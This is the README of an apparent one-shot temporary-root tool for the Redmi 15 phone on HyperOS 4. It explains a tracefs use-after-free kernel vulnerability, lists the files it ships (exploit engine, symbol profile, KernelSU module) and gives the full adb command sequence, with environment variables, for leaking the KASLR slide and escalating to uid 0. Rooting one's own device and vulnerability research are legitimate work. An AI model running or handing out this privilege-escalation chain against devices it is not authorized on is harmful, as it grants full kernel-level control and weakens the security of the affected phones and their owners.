# Redmi 15 (creek) 5.15.211 Temporary Root

[简体中文](README.md) | **English**

A one-shot root tool for the Redmi 15 (`creek`, Qualcomm holi/khaje), running
**HyperOS 4 / OS4.0.1.0.XBOMIXM**. No bootloader unlock, no flashing, no
partition changes. **Temporary root — lost on reboot.**

| Item | Details |
|---|---|
| Kernel | `5.15.211-android13-8-00076-gdafddb0e137a-ab16965219` |
| System | OS4.0.1.0.XBOMIXM (Android 13, security patch 2026-12-01) |
| Vulnerability | **CVE-2026-99235** (tracefs hist `field_var` UAF → static_call 8-byte write) |
| Result | fake cred `uid=0` + full caps; loads the KernelSU LKM (`kernelsu-332.ko`) → `/system/bin/su` |
| Status | **Verified on device** (Redmi 15 / OS4.0.1.0 / KernelSU: all 7 steps ✓, 6.57 s total, `su` → `u:r:ksu:s0`, Enforcing) |

> Why not the older exploits: this 5.15.211 kernel already has vendor backports for
> **CVE-2026-43499** (futex PI, used by 5.10 ghostlock) and **CVE-2026-98260**
> (exec + POSIX CPU timer, used by Pad 7 6.1) — confirmed by disassembly.
> **CVE-2026-99235** was fixed only in 5.15.224, so 5.15.211 is still vulnerable
> (BTF still has the unpatched `field_var_hist {hist_data, cmd}` 16-byte layout).

## Usage (Windows)

1. Enable Developer options → USB debugging on the phone, connect via USB, allow ADB.
2. Have adb on the PC (in PATH, or put `adb.exe` next to the scripts).
3. Double-click **`redmi15_root.bat`**:
   - step 1: `mkprofile auto` leaks the KASLR slide (writes `/data/local/tmp/redmi15.runtime`)
   - step 2: `run` exploits → uid 0 → loads `kernelsu-332.ko` → `su`
   - success marker: `ksu: done uid=0 ... enforce=1`
4. Verify:
   ```bat
   adb shell /system/bin/su -c id
   ```
   If `su` doesn't respond / is unauthorized: open KernelSU app → Settings → enable **SuCompat**, retry.

On failure (or after a reboot): double-click **`redmi15_diag.bat`** and send back the `redmi15_diag` folder.

## Command line

```bash
adb push mi_redmi15_root redmi15.profile kernelsu-332.ko ksud ksu.apk /data/local/tmp/
adb shell chmod 755 /data/local/tmp/mi_redmi15_root /data/local/tmp/ksud
adb shell chmod 644 /data/local/tmp/redmi15.profile /data/local/tmp/kernelsu-332.ko /data/local/tmp/ksu.apk

# 1) re-leak the slide on every boot (KASLR is re-randomised)
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/redmi15.profile \
  EK_RUNTIME=/data/local/tmp/redmi15.runtime \
  ./mi_redmi15_root mkprofile auto'

# 2) escalate
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/redmi15.profile \
  EK_RUNTIME=/data/local/tmp/redmi15.runtime \
  EK_UID0=1 EK_NOGATE=1 EK_FAST=1 \
  EK_KO=/data/local/tmp/kernelsu-332.ko EK_KSUD_SRC=/data/local/tmp/ksud \
  EK_MGR=me.weishu.kernelsu \
  ./mi_redmi15_root run'
```

After success the process parks forever to keep the fake cred page alive — **do not kill it**;
a reboot is the only cleanup.

## Repository layout

```
mi_redmi15_root        exploit engine (aarch64 static, CVE-2026-99235 scheme)
redmi15.profile        per-device profile (generated from boot.img with bootsym)
kernelsu-332.ko        KernelSU 3.3.2 GKI android13-5.15 LKM (relinked by the engine to this kernel)
ksud / ksu.apk         KernelSU userspace / manager 3.3.1
apk/redmi15_root.apk   Android app (Shizuku over wireless debugging, runs on the phone)
redmi15_root.bat       Windows one-click root
redmi15_diag.bat       Windows log collector (runs only the safe mkprofile)
USAGE_en.md / USAGE_zh.md   detailed notes (vulnerability check, mechanism, FAQ)
src/                   engine source (juzi-spin from wmdhs12138/CVE-2026-99235-vivo-5.15.197)
build.sh               NDK build for mi_redmi15_root
```

`redmi15.profile` (320 lines): 14 KASLR anchors, 8 core symbols (`trace_event_reg`,
`trace_event_reg.cfi_jt`, `global_trace`, `named_triggers`, `trigger_hist_cmd`, `init_task`,
`ok_to_free_tracepoints`, `selinux_state`), 6 `l2.*`, **286 `sym.*`** (all 246 undefined
imports of the KernelSU LKM resolve), `vermagic=...`, `helpers=0`.

## md5

```
acc3ecde16b5c49f502410b18afe7ac5  mi_redmi15_root
4de9e9513f53940d3c61c28cc07fe28a  redmi15.profile
28832c5aafdfaeb0beae240d1c80b3ff  kernelsu-332.ko
b7b87ee9dc0e57a393a28d88055e06fa  ksud
c8d438ea5948522bfb5911da6ff3d91e  ksu.apk
```

## License & credits

- Engine: `wmdhs12138/CVE-2026-99235-vivo-5.15.197` (MPL-2.0, includes GPL-2.0-only 97935 scheme files);
  upstream `Subtle-profound/CVE-2026-99235` ExtractKit and `Aoki-Shinshi/CVE-2026-99235`; see `LICENSE` / `NOTICE.md`.
- `kernelsu-332.ko` / `ksud` / `ksu.apk`: `tiann/KernelSU` (GPL-2.0 / GPL-3.0).
- Added here: `redmi15.profile` (bootsym on the Redmi 15 boot.img), Windows scripts, docs.

For authorized security research on your own device only.
